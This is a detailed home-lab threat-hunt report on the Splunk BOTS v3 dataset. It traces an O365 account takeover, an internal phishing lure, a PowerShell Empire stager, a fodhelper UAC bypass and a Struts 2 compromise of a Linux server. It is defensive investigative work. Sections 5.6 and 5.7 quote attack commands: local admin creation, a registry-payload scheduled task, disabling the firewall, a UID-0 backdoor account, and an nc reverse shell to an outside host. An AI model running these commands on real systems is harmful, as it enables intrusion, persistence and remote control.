# Threat Hunt: Frothly Intrusion (Splunk BOTS v3)

**Type:** Home lab · hypothesis-driven threat hunt · **SIEM:** Splunk Enterprise (self-hosted) · **Dataset:** Splunk Boss of the SOC v3 (pre-indexed) · **Sources used:** Sysmon, Windows event logs, Azure AD sign-ins, O365 management activity, O365 message trace, SMTP (Splunk Stream), osquery, network flows

---

## Summary

A compromised Office 365 account was used to phish the company from the inside. On 20 August 2018, an attacker signed into employee Bruce Gist's O365 account from Hong Kong, 52 seconds after Bruce's own sign-in from Denver. MFA wasn't required for those sign-ins, and the attacker had the password before their first attempt. A first phishing email with a macro attachment had its attachment stripped by Microsoft's email protection. Two minutes later the attacker uploaded a Windows shortcut disguised as party photos (`BRUCE BIRTHDAY HAPPY HOUR PICS.lnk`) to Bruce's OneDrive and emailed an anonymous link to the company-wide `allhands@` list.

Eight laptops downloaded the file and three ran it, launching a PowerShell Empire stager that called back to `45.77.53.176:443`. On FYODOR-L the attacker escalated privileges with a `fodhelper.exe` UAC bypass, created a local admin account, set up and later removed a SYSTEM scheduled task, turned off the Windows Firewall, scanned the internal subnet, and exploited an Apache Struts 2 application on the Linux server **hoth** (`192.168.9.30`). There, commands ran as a service account (uid 111) and as root (uid 0); the attacker compiled a local exploit, created a hidden root-level account `tomcat7` (gone again by mid-afternoon), and opened a reverse shell to `45.77.53.176:8088` that moved more than 1 MB. The attacker also signed into Fyodor's O365 account and changed mailbox permissions. By 15:52 an administrator had disabled Bruce's account.

No questions or walkthroughs were used. Findings come from the data, and every claim is labelled:

- **Observed:** seen directly in the logs.
- **Inferred:** follows from what was observed, not directly proven.
- **Open:** not yet confirmed; listed under [Open questions](#9-open-questions).

**Times:** all times are 20 August 2018 as displayed by this Splunk instance, which shows **UTC+1**. Raw UTC fields in the events (such as `CreationTime` and `signinDateTime`) are one hour earlier: 10:51:09 here is 09:51:09Z.

---

## 1. Lab setup

| Component | Detail |
|---|---|
| SIEM | Splunk Enterprise 10.4.0 on an Ubuntu Server VM, searched from Kali Linux over a host-only network (VMware Workstation; see [cybersecurity-home-lab](https://github.com/praise111/cybersecurity-home-lab)) |
| Dataset | BOTS v3, `botsv3_data_set.tgz` (about 320 MB, pre-indexed), MD5 checked against the published value |
| Install | Downloaded with `curl`, extracted with `tar -xzf` into `$SPLUNK_HOME/etc/apps`, Splunk restarted |
| Add-ons | Common Information Model, Microsoft Windows, Sysmon, AWS, Microsoft Office 365, Splunk Stream, URL Toolbox |

Problems solved during setup:

1. **"No results found" after install.** The first extraction nested the app one folder too deep. Re-extracting in one step with `tar -xzf … -C etc/apps` fixed it.
2. **Sysmon and Windows sourcetypes "disappeared."** Current Windows and Sysmon add-ons rename the old long sourcetypes at search time (`XmlWinEventLog:Microsoft-Windows-Sysmon/Operational` becomes `XmlWinEventLog`, with the channel moved into `source`). `tstats` still showed the old names because it reads index-time values. Searches were rewritten to filter on `source`.
3. **Unreadable Cisco NVM fields** (`sa`, `da`, `dp`, `pn`, `ppn`). The CiscoNVM app the dataset was built with is no longer listed on Splunkbase. Keys were mapped using Cisco's NVM field reference.

## 2. Data inventory

![Dataset totals: 30 hosts, 107 sourcetypes, 1,944,092 events](./images/03-dataset-totals.png)

| Measure | Value |
|---|---|
| Events | 1,944,092 |
| Sourcetypes | 107 |
| Hosts | 30 |
| Time range | 2018-08-20 05:00:03 to 2019-09-19 19:10:50 |

**The data effectively covers one day.** 1,944,091 events fall on 20 August 2018; a single event is dated 19 September 2019 (an outlier, not investigated). The hunt window is 20 August 2018.

![First and last event timestamps](./images/02-time-range.png)

![Events per day: all but one on 2018-08-20](./images/05-events-per-day.png)

**Largest sourcetypes** (full list in `data-inventory/`):

| Sourcetype | Events | Group |
|---|---|---|
| syslog | 283,976 | Endpoint (Linux) |
| stream:ip | 227,872 | Network |
| osquery:results | 219,997 | Endpoint (Linux) |
| stream:dns | 218,456 | Network |
| stream:udp | 157,960 | Network |
| winhostmon | 129,679 | Endpoint (Windows) |
| aws:cloudwatchlogs | 115,145 | Cloud |
| aws:cloudwatchlogs:vpcflow | 97,448 | Cloud / network |
| stream:tcp | 84,031 | Network |
| osquery:info | 83,961 | Endpoint (Linux) |
| cisco:asa | 80,192 | Network (firewall) |
| wineventlog:security | 46,469 | Endpoint (Windows) |
| stream:mysql | 42,541 | Network |
| aws:rds:audit | 35,192 | Cloud |
| stream:http | 24,191 | Network |
| xmlwineventlog:microsoft-windows-sysmon/operational | 9,212 | Endpoint (Windows) |
| aws:cloudtrail | 6,571 | Cloud |

![Sourcetype event counts (first page of 107)](./images/01-sourcetype-counts.png)

**Busiest hosts:**

| Host | Events | Sourcetypes | Role |
|---|---|---|---|
| hoth | 382,718 | 40 | Linux web server hosting the Struts 2 app (`192.168.9.30`); identified during the hunt |
| serverless | 247,791 | 5 | Not a machine: a label for cloud service logs |
| gacrux.i-0920036c8ca91e501 | 175,345 | 34 | AWS EC2 instance |
| mars.i-08e52f8b5a034012d | 158,512 | 32 | AWS EC2 instance |
| bstoll-l | 101,918 | 21 | Employee laptop |
| matar | 84,337 | 8 | Server |
| ip-172-16-0-109.ec2.internal | 83,673 | 9 | AWS EC2 instance |
| frothly-fw1 | 80,192 | 1 | Firewall |
| splunkhwf.froth.ly | 78,478 | 1 | Splunk heavy forwarder |
| btun-l, pcerf-l, fyodor-l, mkraeus-l, jwortos-l, abungst-l | 52,335–76,371 | 17–19 | Employee laptops |

![Top 15 hosts by event count, with number of sourcetypes sent](./images/04-top-hosts.png)

## 3. Method

The dataset holds several overlapping stories mixed with normal activity, so the hunt was run as a lead log rather than a single storyline:

1. **Sweep** each data category for anything unusual, logging each as a lead.
2. **Triage** leads, ruling out the benign ones with a reason.
3. **Group** leads that share a host, user, IP or time window into a case, then build a timeline.

The main technique was **stacking**: count every value of a field and read from the rarest end. The endpoint sweep stacked Sysmon process-creation events by process (E1), by parent→child pair (E2), and by command-line length (E3).

An early mistake shaped the rest of the hunt: searching `sourcetype=WinEventLog EventCode=1` for process creation returned time changes and service messages from the System and Application logs. Event ID 1 is process creation only in the Sysmon channel.

![EventCode=1 outside Sysmon: time changes and service messages from the System and Application logs](./images/07-eventcode1-wrong-channel.png)

![Sysmon process-creation events: 3,616 events, all in the Sysmon channel](./images/06-sysmon-process-fields.png)

![E1: processes stacked by host, rarest first; iexeplorer.exe on FYODOR-L](./images/09-e1-rare-processes.png)

![E2: parent→child pairs, rarest first; PowerShell launching iexeplorer.exe 17 times](./images/09-e2-parent-child-pairs.png)

![E3: longest command lines, showing the fodhelper PowerShell and iexeplorer.exe](./images/08-longest-command-lines.png)

## 4. Leads

| ID | Lead | Where | Outcome |
|---|---|---|---|
| L01 | `putty.exe`, once each on 3 hosts | Sysmon | Likely admin activity; not verified (open) |
| L02 | `whoami.exe` ×6 launched by PowerShell | FYODOR-L | Discovery; Case 1 |
| L03 | `iexeplorer.exe` in `C:\Windows\Temp\unziped\lsof-master\`, launched by PowerShell ×17, command lines up to 8,192 characters | FYODOR-L | Struts 2 exploit tool; Case 1 |
| L04 | Hidden PowerShell reading a registry value and running it with `-enc`, launched by `fodhelper.exe` | FYODOR-L | UAC bypass; Case 1 |
| L05 | `BRUCE BIRTHDAY HAPPY HOUR PICS.lnk` downloaded by Edge | FYODOR-L + 7 hosts | The lure; Case 1 |
| L06 | PowerShell connecting to `45.77.53.176` | FYODOR-L, ABUNGST-L | Empire C2; Case 1 |
| L07 | `powershell.exe -enc` launched by `WmiPrvSE.exe` as `NT AUTHORITY\SYSTEM` at 11:15:27 | FYODOR-L | Case 1; purpose open |

L02–L06 share FYODOR-L and a 13-second window (download → PowerShell → outbound connection), so they were grouped into **Case 1**.

## 5. Case 1: Compromised O365 account → internal phishing → endpoint and server compromise

### 5.1 Timeline

| Time (UTC+1) | Event | Status |
|---|---|---|
| 10:50:17 | bgist signs in from `157.97.121.5` (Denver, US) | Observed |
| 10:51:09 | bgist signs in from `104.207.83.63` (Hong Kong), 52 s later; MFA not required | Observed |
| 10:55:12–14 | Macro email "Draft Financial Plan for Brewery FY2019"; attachment replaced by `Malware Alert Text.txt` | Observed |
| 10:57:17 | Three decoy images uploaded to a "Birthday Pictures" folder in bgist's OneDrive from `104.207.83.63` | Observed |
| 10:57:33 | Lure `.lnk` uploaded to the same folder | Observed |
| 10:58:02 | Anonymous edit link created and the file shared (`AnonymousLinkCreated`, `SharingSet`) | Observed |
| 10:58:43 | "Wild Birthday Extravaganza!!!" emailed to `allhands@froth.ly` with the link | Observed |
| 10:59:18 | First download of the lure (JWORTOS-L) | Observed |
| 10:59:48 | **First execution:** BSTOLL-L runs the stager | Observed |
| 11:00:54 | ABUNGST-L runs the stager | Observed |
| 11:01:33 | FYODOR-L downloads the lure | Observed |
| 11:01:41 | FYODOR-L runs the stager (`powershell.exe` launched by `browser_broker.exe`) | Observed |
| 11:01:46 | FYODOR-L (`192.168.70.186`) connects to `45.77.53.176`; 3,850 connections follow | Observed |
| — | Discovery on FYODOR-L: `whoami` ×6, `whoami /groups`, `netstat -nao`, `wmic os get LocalDateTime` | Observed |
| 11:07:05 | PowerShell (Medium integrity) launches `fodhelper.exe`; a registry payload is written | Observed |
| 11:07:06 | `fodhelper.exe` launches PowerShell at **High** integrity | Observed |
| 11:08:17 | `svcvnc` local account created | Observed |
| 11:08:35 | `svcvnc` added to Administrators | Observed |
| 11:09:44 | `Updater` scheduled task created (SYSTEM, daily 18:45) | Observed |
| 11:15:27 | `WmiPrvSE.exe` launches encoded PowerShell as SYSTEM | Observed; purpose open |
| 11:16:54 | `Updater` task deleted | Observed |
| 11:40:07 | Last Hong Kong sign-in event for bgist | Observed |
| 11:43:10 | `hdoor.exe` (launched by PowerShell) scans `192.168.9.1–50` | Observed |
| 11:46:29 | Windows Firewall turned off on all profiles | Observed |
| 11:47:43 | Attacker signs into fyodor@froth.ly from `104.207.83.63` | Observed |
| 11:48–12:10 | Mailbox search; send-as and mailbox access on ghoppy, from Fyodor's account | Observed |
| 12:05:40 | First Struts exploit command (`whoami`) sent from FYODOR-L to hoth | Observed |
| 12:06:07 | Earliest osquery record on hoth of the exploit commands, as **uid 111** (includes compiling `colonel.c`) | Observed |
| 12:07:03 | `useradd … tomcat7` sent (runs as uid 111, so it fails) | Observed |
| 12:08:36 | `colonel` exploit source uploaded to hoth as Base64 | Observed |
| 12:12:51 | `mknod /tmp/backpipe p` sent | Observed |
| 12:13:56 | Reverse shell (`nc 45.77.53.176 8088`) sent; hoth's `ps`/`netstat` show the connection from 12:14:24 | Observed |
| 12:17:59 | Earliest osquery record of commands as **uid 0** (root), including `useradd … tomcat7` | Observed |
| 12:24:44 | hoth syslog: `useradd` creates `tomcat7` (UID 0, GID 0) | Observed |
| 12:28:28 | stream:ip record hoth ↔ `45.77.53.176`: 1,129,814 and 1,847 bytes | Observed |
| 12:28:40 | BSTOLL-L runs the lure's stager a second time | Observed |
| 12:29:21 | TCP flow hoth:38842 → `45.77.53.176:8088` logged: 1,150,642 and 45,603 bytes | Observed |
| 12:32:12 | FYODOR-L runs `fodhelper.exe` again; a second registry payload is written | Observed |
| 12:33:45–12:34:00 | Backpipe and reverse shell sent to hoth a second time | Observed |
| 13:48–15:33 | `tomcat7` removed from hoth (corrected inventory times) | Observed window; who removed it is open |
| 15:50:45 | bgist signs in from `157.97.121.132` (Denver) | Observed |
| 15:52:23 | bgist's sign-ins start failing: "The account has been disabled by an administrator" | Observed |

### 5.2 Initial access: Bruce Gist's O365 account

![Azure AD sign-ins for bgist: Denver, then Hong Kong 52 seconds later, then Denver again in the afternoon](./images/10-bgist-signins.png)

**Observed:** bgist@froth.ly signed in from `157.97.121.5` (Denver, US) at 10:50:17, then from `104.207.83.63` (Hong Kong) at 10:51:09, 52 seconds later. One person can't be in both places: the "impossible travel" pattern. Hong Kong sign-in events continue until 11:40:07. In the afternoon (15:50:45 onwards) bgist signs in from `157.97.121.132`, again in Denver.

**Inferred:** the Denver sign-ins are Bruce himself. His afternoon sign-ins come from the same city and a neighbouring address. Whether other staff also use these addresses wasn't checked.

![An attacker sign-in event: mfaRequired false, deviceInformation ";;aBrowser 3.5;"](./images/11-attacker-signin-mfa.png)

**Observed:** the attacker's sign-ins succeeded with **`mfaRequired: false`** and no MFA method or result recorded. The sign-in at 10:51:25 was to "Office365 Shell WCSS-Client", with device information `;;aBrowser 3.5;`. Across the session the account reached the Office 365 portal, O365 suite, Exchange Online and the Azure portal.

**Observed:** MFA wasn't applied to every sign-in. Of 220 sign-ins in the dataset, 37 (across 4 accounts) required MFA. bgist had 2 sign-ins that required it and 18 that didn't; fyodor and bstoll show the same mix. The attacker's sign-ins all fell on the no-MFA side. Which applications or conditions triggered MFA wasn't checked.

![Successful logins from 104.207.83.63: 12 for bgist, 6 for fyodor](./images/12-attacker-ip-logins.png)

**Observed:** `104.207.83.63` produced 18 successful `UserLoggedIn` events: 12 for bgist and 6 for fyodor.

**The attacker's User-Agent claims to be North Korea's Red Star OS:** `Mozilla/5.0 (X11; U; Linux i686; ko-KP; rv: 19.1br) Gecko/20130508 Fedora/1.9.1-2.5.rs3.0 NaenaraBrowser/3.5b4`. `ko-KP` is Korean (North Korea), and Naenara is the state browser bundled with Red Star OS. A User-Agent is text the client chooses to send, and the sign-in location (Hong Kong) doesn't match it, so this is a claim in the data, not attribution.

![Uploads, link creation and sharing from 104.207.83.63, all with the NaenaraBrowser User-Agent](./images/24-upload-link-sharing.png)

**Observed:** failed sign-ins are collected (10 in the dataset), and none came from `104.207.83.63` or hit bgist's account before 10:51.

**Inferred:** the attacker already had Bruce's password before their first attempt. How they got it is outside this data.

**Observed:** from 15:52:23, bgist's own sign-ins from Denver fail with "User account is disabled. The account has been disabled by an administrator."

**Inferred:** Frothly had detected the compromise and disabled the account by then. Together with `tomcat7` disappearing from hoth between 13:48 and 15:33, this suggests response activity that afternoon.

### 5.3 Delivery: two internal phishing emails

**Attempt 1 (10:55:12–14): attachment blocked.**

![Message trace and SMTP records for "Draft Financial Plan for Brewery FY2019"](./images/14-macro-email.png)

**Observed:** "Draft Financial Plan for Brewery FY2019" was sent from bgist to ghoppy, bstoll, abungstein, fyodor and an external address (`ubuntu@ec2-52-38-112-145.us-west-2.compute.amazonaws.com`). It appears in O365 message trace at 10:55:12–13 and in SMTP at 10:55:14. The body asked recipients to enable macros. The attachment arrived as `Malware Alert Text.txt`, which is what Microsoft's email protection substitutes when it removes a malicious attachment.

![The macro email: attach_filename "Malware Alert Text.txt" and the "enable macros" body](./images/25-macro-email-attachment.png)

**Attempt 2 (10:58:43): delivered.**

**Observed:** at 10:57:17 the attacker uploaded three ordinary-looking images (`stout-2.jpg`, `stout.png`, `morebeer.jpg`) to `/personal/bgist_froth_ly/Documents/Birthday Pictures/`, then at 10:57:33, 2 minutes 19 seconds after the first email, the `.lnk`. At 10:58:02 they created an **anonymous edit** link to it and shared it, and at 10:58:43 emailed it from bgist to `allhands@froth.ly`, the company-wide distribution list. The SMTP record shows delivery to the mail server `172.31.38.181` on port 25.

![The lure email in SMTP: body, link, destination 172.31.38.181:25](./images/15-lure-email-smtp.png)

> Check out the pictures from my 28th birthday and beer bash last night. Good times were had by all!
> `https://frothly-my.sharepoint.com/:u:/g/personal/bgist_froth_ly/EZkCoQpVhn5PspOWXMaZ9IoBAeA-tbZnvYCboJfcH1cEBg?e=CMDX2m`

The link was decoded from the email's quoted-printable encoding (`=3D` is `=`, and a trailing `=` is a line break).

![Fields from the attacker's O365 activity, including the sharing EventData (Limited Access System Group, Contribute, Edit)](./images/13-attacker-o365-fields.png)

**Inferred:** the attacker switched from an attachment to a link because the attachment was blocked. The timing supports it, but intent can't be observed.

The SharePoint "Limited Access System Group" seen in the sharing events is created automatically by SharePoint, so it doesn't show who was targeted. The `allhands@` list does.

### 5.4 Execution and scope across hosts

![Lure file events by host: 10 events on 8 hosts](./images/16-lure-downloads-by-host.png)

| Host | Lure downloaded | Stager ran (PowerShell from `browser_broker.exe`) | C2 connections in Sysmon |
|---|---|---|---|
| JWORTOS-L | 10:59:18 | Not observed | Not observed |
| ABUNGST-L | 10:59:24 | **11:00:54** | **1,070** (from `192.168.24.128`) |
| PCERF-L | 10:59:28 | Not observed | Not observed |
| BTUN-L | 10:59:30 | Not observed | Not observed |
| BSTOLL-L | 10:59:41 | **10:59:48 and 12:28:40** | Not observed |
| BGIST-L | 11:00:06 | Not observed | Not observed |
| FYODOR-L | 11:01:33 | **11:01:41** | **3,850** (from `192.168.70.186`) |
| MKRAEUS-L | 11:03:13 | Not observed | Not observed |

![Hidden PowerShell executions by host, including the fodhelper and WmiPrvSE launches](./images/17-stager-executions.png)

![Sysmon network connections to 45.77.53.176 by host](./images/18-c2-connections-by-host.png)

**Observed:** BSTOLL-L was the first machine to run the stager (10:59:48), seven seconds after downloading it, and ran it again at 12:28:40. BudStoll's machine has two download records, and one copy was saved as `BRUCE BIRTHDAY HAPPY HOUR PICS (4).lnk`. PCERF-L also has two download records, one in the normal `Downloads` folder rather than Edge's temporary folder. Splunk Stream independently records ABUNGST-L (`192.168.24.128`) connecting to `45.77.53.176:443` at 12:29:03.

**Open:** "Not observed" for five hosts means no execution evidence was found. Confirming that those hosts send Sysmon data at all, and checking antivirus records, is still to do. The Symantec events are forwarded by the SEPM management server, so their `host` field is the manager, not the endpoint. BSTOLL-L ran the stager twice, but no C2 connection appears in Sysmon; network sources weren't checked for it.

### 5.5 The Empire stager

The command line at 11:01:41 carried a Base64 (UTF-16LE) PowerShell script. Decoded in CyberChef, it:

1. Disables PowerShell script block logging.
2. Bypasses AMSI (Windows' script-scanning interface).
3. Contacts `https://45.77.53.176:443/admin/get.php` with a hard-coded cookie and User-Agent.
4. Downloads a second stage, decrypts it with RC4 and runs it in memory.

![The stager's command line on FYODOR-L at 11:01:41: powershell -noP -sta -w 1 -enc …](./images/26-stager-command-line.png)

![CyberChef: From Base64 + Decode text (UTF-16LE); the first lines disable script block logging](./images/27-cyberchef-decoded-stager.png)

**Observed:** this is the standard PowerShell Empire launcher (decoded content).

![FYODOR-L, 11:01:33–11:01:38: the .lnk .partial files, a Defender network event and Zone.Identifier streams](./images/28-fyodor-lure-download.png)

**Observed:** Fyodor's browser saved two copies (`… PICS.lnk` at 11:01:33 and `… PICS (1).lnk` at 11:01:36). At 11:01:37 Windows Defender (`MsMpEng.exe`) made a network connection, and at 11:01:38 `browser_broker.exe` wrote `Zone.Identifier` streams (Sysmon Event ID 15), the Mark of the Web that flags a file as downloaded. Neither stopped the stager running three seconds later.

![FYODOR-L (192.168.70.186) connecting repeatedly to 45.77.53.176](./images/19-fyodor-c2-connections.png)

**Inferred:** the C2 traffic is HTTPS, so URLs inside it aren't visible in Sysmon or Stream. That the beacons request `/admin/get.php` comes from the stager, not from traffic. The beacon interval wasn't measured.

### 5.6 FYODOR-L: discovery, privilege escalation, persistence

**Observed (discovery):** `whoami` (×6, from PowerShell), `whoami /groups` (checks group membership and integrity level), `netstat -nao | findstr /r "LISTENING"`, and `wmic os get LocalDateTime /value`.

![fodhelper UAC bypass and the admin actions that followed, with IntegrityLevel](./images/21-fodhelper-integrity-persistence.png)

**Observed (UAC bypass):** at 11:07:05 the Empire PowerShell, running at **Medium** integrity, launched `fodhelper.exe`. At 11:07:06 `fodhelper.exe` launched:

```
powershell.exe -NoP -NonI -W Hidden -c $x=$((gp HKCU:Software\Microsoft\Windows Update).Update); powershell -NoP -NonI -W Hidden -enc $x
```

at **High** integrity. `fodhelper.exe` auto-elevates without a UAC prompt. Every admin action after it runs at High integrity, confirming the bypass worked. The bypass was run a second time at 12:32:12.

**Observed (registry):** both registry payload writes were made by `powershell.exe` (the Empire agent), at 11:07:05 and 12:32:12, not by the `.lnk`.

**Inferred:** both writes line up with the two `fodhelper.exe` runs, so they are most likely the `HKCU\Software\Microsoft\Windows Update` value the bypass reads. The write of `HKLM\Software\Microsoft\Network\debug` (used by the `Updater` task) wasn't found.

**Observed (persistence and defence evasion, all at High integrity):**

```
11:08:17  net.exe user /add svcvnc Password123!
11:08:35  net.exe localgroup administrators svcvnc /add
11:09:44  schtasks.exe /Create /F /RU system /SC DAILY /ST 18:45 /TN Updater /TR "powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKLM:\Software\Microsoft\Network debug).debug)))\""
11:16:54  schtasks.exe /Delete /TN Updater /F
11:46:29  netsh.exe advfirewall set allprofiles state off
```

The `Updater` task ran a payload stored in a registry value, so nothing was written to disk as a file. It was deleted seven minutes after it was created.

**Observed (L07):** at 11:15:27, `WmiPrvSE.exe` (the WMI provider host) launched an encoded PowerShell command as `NT AUTHORITY\SYSTEM`. PowerShell started through WMI as SYSTEM is a common way for attack frameworks to run code with the highest privileges. What it ran wasn't decoded (open).

**Observed (internal scan, 11:43:10, launched by PowerShell):** `C:\windows\temp\hdoor.exe -hbs 192.168.9.1-192.168.9.50 /b /m /n`.

![hdoor.exe launched by PowerShell at 11:43:10](./images/29-hdoor-scan.png)

**Inferred:** the scan range covers hoth (`192.168.9.30`), and the first Struts exploit command followed 22 minutes later (12:05:40). The scan's results aren't in the logs, so "this is how the attacker found the server" is an inference.

### 5.7 The Struts 2 attack on hoth (192.168.9.30)

The exploit tool was `C:\Windows\Temp\unziped\lsof-master\iexeplorer.exe`, named to resemble Internet Explorer's `iexplore.exe` and placed in a folder named like a GitHub download of the Linux `lsof` tool. It ran 17 times with PowerShell as parent, against `http://192.168.9.30:8080/frothlyinventory/showcase.action`. The `.action` extension is characteristic of **Apache Struts 2**, which has a history of remote code execution flaws. Two command lines were 7,840 and 8,192 characters long; 8,192 may be a logging limit, so the longest may be truncated.

Commands sent through the exploit, with the times FYODOR-L's Sysmon logged them (each of the 17 runs appears twice; HTML entities decoded):

```
12:05:40  whoami
12:06:01  id
12:06:20  groups
12:06:38  cat /etc/passwd
12:07:03  useradd -ou 0 -g 0 -M -N -r -s /bin/bash tomcat7 -p davidverve.com
12:07:27  uname -a
12:07:46  lsb_release -a
12:08:36  echo <Base64> > /tmp/colonel
   …      ls -lf /tmp ; base64 --decode /tmp/colonel > /tmp/colonel.c ; cat /tmp/colonel.c ; md5sum /tmp/colonel.c
12:12:51  mknod /tmp/backpipe p
12:13:56  /bin/sh 0</tmp/backpipe | nc 45.77.53.176 8088 1>/tmp/backpipe
12:33:45  mknod /tmp/backpipe p                                    (second shell)
12:34:00  /bin/sh 0</tmp/backpipe | nc 45.77.53.176 8088 1>/tmp/backpipe
```

A Base64 string beginning with a JPEG header was also sent; what it was for wasn't determined.

**What the server's own logs show:**

![osquery on hoth: commands by uid. uid 111 from 12:06:07 (including gcc colonel.c), uid 0 from 12:17:59](./images/22-hoth-osquery-uid.png)

**Observed:** osquery on **hoth** recorded the commands running there. The earliest records, logged at 12:06:07, are under **uid 111** (a non-root service account): `whoami`, `base64 --decode /tmp/colonel`, `cat`, `md5sum`, `mknod`, `nc 45.77.53.176 8088`, a `useradd` attempt, and **`gcc colonel.c -o colonelnew`**, which compiled the uploaded source into a program.

**Observed:** records logged from 12:17:59 show commands as **uid 0** (root): `whoami` and `useradd -ou tomcat7 -p ilovedavidverve 0 -g 0 -M -N -r -s /bin/bash`. The password differs from the one in the earlier attempt (`davidverve.com`).

**Inferred:** `colonelnew` (from `colonel.c`, read aloud: "kernel") is a local privilege-escalation exploit used to get from uid 111 to root. The compile is observed; running it isn't in the results. A `useradd` run as uid 111 fails without root, which explains why it was repeated as root.

**Observed:** the `tomcat7` account was created. Its flags give UID 0 and GID 0 (`-o` allows a duplicate UID), no home directory and a system account: a hidden root-equivalent account named to blend in with a Tomcat service account.

![hoth's account inventory listing tomcat7 with user_id=0 (this source's timestamps run one hour behind)](./images/30-tomcat7-account.png)

**Observed:** hoth's syslog records the account's creation, `useradd[12815]: new user: name=tomcat7, UID=0, GID=0, home=/home/tomcat7, shell=/bin/bash`, at **12:24:44** (11:24:44 UTC), after the commands had started running as root.

**Observed:** hoth's account inventory (`Unix:UserAccounts`) lists `tomcat7` with `user_id=0` and `user_group_id=0` in two snapshots, but not in the snapshot before them or the two after them. Its list of accounts with login rights shows `root`, `klagerfield` and `tomcat7`.

**Inferred:** the inventory's timestamps run exactly one hour behind every other source. Its snapshot stamped "11:24:58" came 14 seconds after the syslog `useradd` entry (12:24:44), while hoth's `ps` and `netstat` inputs, which aren't offset, show the reverse shell 28 seconds after FYODOR-L sent it. Corrected, `tomcat7` is present at 12:24:58 and 13:48:24 and **gone by 15:33:35**.

**Open:** who removed `tomcat7` between 13:48 and 15:33 (the attacker cleaning up, or Frothly responding), and how.

![Stream records of hoth's connections to 45.77.53.176, including port 8088](./images/31-reverse-shell-traffic.png)

**Observed:** the reverse-shell command was sent at 12:13:56. One second later Stream logged an HTTP request to hoth's Struts app on port 8080 from `192.168.8.103`, and hoth's `ps` and `netstat` inputs show the connection to `45.77.53.176` from 12:14:24. The backpipe and shell were sent a second time at 12:33:45–12:34:00.

**Inferred:** `192.168.8.103` is FYODOR-L's traffic as seen on the server network after address translation; FYODOR-L itself is `192.168.70.186`.

**Observed:** Splunk Stream logged a TCP flow from hoth (`192.168.9.30:38842`) to `45.77.53.176:8088` at 12:29:21, with 1,150,642 bytes in one direction and 45,603 in the other, plus a stream:ip record at 12:28:28 with 1,129,814 and 1,847 bytes. More than a megabyte moved over the attacker's connection. Which way it went (data taken from hoth, or tools sent to it) depends on how Stream labels direction, and is open.

**Inferred:** that this was an interactive shell follows from the `nc` command.

This section is also the main lesson of the hunt: the commands on FYODOR-L only showed what was sent. Reading "`whoami` → root" from them would have been wrong; the server's data shows the first commands ran as uid 111.

### 5.8 Fyodor's O365 account

**Observed:** the attacker signed into fyodor@froth.ly from `104.207.83.63` at 11:47:43, 46 minutes after FYODOR-L was compromised.

![Sysmon event types collected on FYODOR-L: 1, 3, 5, 6, 11, 13, 15; no 10](./images/23-fyodor-sysmon-eventcodes.png)

**Inferred:** the credentials were taken from the laptop. Sysmon on FYODOR-L records event types 1, 3, 5, 6, 11, 13 and 15, but not 10 (process access), so access to LSASS couldn't be checked: no visibility.

![Fyodor's O365 activity after 11:47](./images/20-fyodor-o365-activity.png)

| Time | IP | Operation | Meaning | Attacker? |
|---|---|---|---|---|
| 11:48:28 | 104.207.83.63 | `New-MailboxSearch` | eDiscovery search across mailboxes | Yes (known IP) |
| 12:09:59 | 104.207.83.63 | `Add-RecipientPermission` (ghoppy) | Send-as rights on ghoppy's mailbox | Yes |
| 12:10:00 | 104.207.83.63 | `Add-MailboxPermission` (ghoppy) | Access to ghoppy's mailbox | Yes |
| 12:21:40 | 199.66.91.253 | `New-TransportRule` | New mail-flow rule | Likely (inferred) |
| 12:27:29 | 199.66.91.253 | `Update-RoleGroupMember` (Discovery Management) | Change to eDiscovery rights | Likely (inferred) |
| 12:43:02 | 2a01:111:f100:1002::4134:c440 | `Set-Mailbox` (klagerfield) | Mailbox settings changed | Open |
| 12:49:42 | 107.77.213.96 | `FileSyncUploadedFull` `blargh.tgz` | Archive synced into Fyodor's OneDrive | Open |
| 12:54:29+ | 199.66.91.253 | OneDrive page views (macOS, Chrome 67) | Someone browsing Fyodor's OneDrive | Likely (inferred) |

**Observed:** `199.66.91.253` (Clarkson Village) first appears on Fyodor's account 4.3 minutes after the Hong Kong session (impossible-travel results). It produced failed sign-ins on fyodor at 12:17:08 and 12:17:18, then on klagerfield at 12:42:37, 12:43:14 ("entered expired password") and 12:43:24. The `Set-Mailbox` change on klagerfield's mailbox was made at 12:43:02, in the middle of those attempts.

**Inferred:** `199.66.91.253` is most likely a second attacker address. It follows the Hong Kong session, tries passwords on another account, and made the transport-rule and role-group changes from Fyodor's account.

**Inferred:** after taking over Fyodor's account, the attacker targeted email: a mailbox search and delegate access to ghoppy's mailbox. The parameters of the later Exchange changes, and who is behind `107.77.213.96` and the IPv6 address, weren't examined.

## 6. Indicators of compromise

| Type | Indicator | Context |
|---|---|---|
| IP | `104.207.83.63` | Attacker sign-ins to bgist and fyodor (Hong Kong) |
| IP | `45.77.53.176` | Empire C2 (443) and reverse-shell listener (8088) |
| URL | `https://45.77.53.176:443/admin/get.php` | Empire staging URI (from decoded stager) |
| Cookie | `PthAVgs=bKQxpuOd5LPCjyfRC1BxPqQ8FWI=` | Empire stager |
| User-Agent | `Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko` | Empire default (also a normal IE11 string) |
| User-Agent | `… ko-KP … NaenaraBrowser/3.5b4` | Attacker's O365 sessions |
| RC4 key | `` 1AB<Yk6Z4#+vVu%o5}8&M-9UL~l `` | Empire staging key |
| File | `BRUCE BIRTHDAY HAPPY HOUR PICS.lnk` | Lure |
| Email subject | `Wild Birthday Extravaganza!!!` | Lure email |
| Email subject | `Draft Financial Plan for Brewery FY2019` | Macro email (attachment stripped) |
| File | `C:\Windows\Temp\unziped\lsof-master\iexeplorer.exe` | Struts 2 exploit tool |
| File | `C:\windows\temp\hdoor.exe` | Network scanner |
| Account | `svcvnc` (FYODOR-L, password `Password123!`) | Local admin persistence |
| Scheduled task | `Updater` (SYSTEM, daily 18:45) | Persistence (later deleted) |
| Registry | `HKCU\Software\Microsoft\Windows Update` (`Update`) | Payload for UAC bypass |
| Registry | `HKLM\Software\Microsoft\Network` (`debug`) | Payload for `Updater` task |
| Account | `tomcat7` (UID 0 on hoth, password `ilovedavidverve`) | Backdoor |
| Files | `/tmp/colonel`, `/tmp/colonel.c`, `colonelnew`, `/tmp/backpipe` | Server-side tooling |
| URL | `http://192.168.9.30:8080/frothlyinventory/showcase.action` | Exploited Struts 2 endpoint |

## 7. MITRE ATT&CK mapping

| Tactic | Technique | Evidence |
|---|---|---|
